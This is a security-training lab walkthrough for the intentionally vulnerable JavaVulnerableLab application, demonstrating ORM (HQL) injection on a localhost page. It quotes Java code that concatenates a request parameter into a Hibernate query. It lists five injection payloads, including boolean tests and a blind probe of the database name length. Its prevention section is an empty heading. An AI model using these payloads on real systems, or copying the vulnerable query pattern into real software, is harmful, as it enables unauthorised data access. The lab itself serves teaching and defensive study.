### Lab2: ORM Injection

**Step 1:**

http://localhost:8080/JavaVulnerableLab/Injection/orm.jsp

**Step 2:**

If you observe the URL, will have id=1

**Step 3:**

Look at the below file

orm.jsp

**Step 4:**

Line 43

```java
 configuration.addResource("Users.hbm.xml");
```

Line 50 - Print Whatever is replied from the Query

```java
out.print(queryUsers(ormSession,request.getParameter("id")));
```


Line10

```java

private static String queryUsers(Session session,String id) {
        Query query = session.createQuery("from Users where id="+id);                 
        List <Users>list = query.list();
        java.util.Iterator<Users> iter = list.iterator();
        String results="Details:<br/>---------------<br/>";
        if (iter.hasNext()) { 
            Users users = iter.next();
           results+= "Name: " + users.getUsername() +"<br/> About: " + users.getAbout();
        }
         session.getTransaction().commit();
        return results;
        
    }

```

**Step 4: Now Lets Change the Payload**

Payload - 1

 **```id=2'```**

Payload - 2

**```id=2 and 1=1```**

Payload - 3

**```id=2 and 1=2```**

Payload - 4

**```id=2 and char_length(database())=1```**

Payload - 5

**```id=2 and char_length(database())=3```**

### ORM Injection Prevention

Now Show the Final file




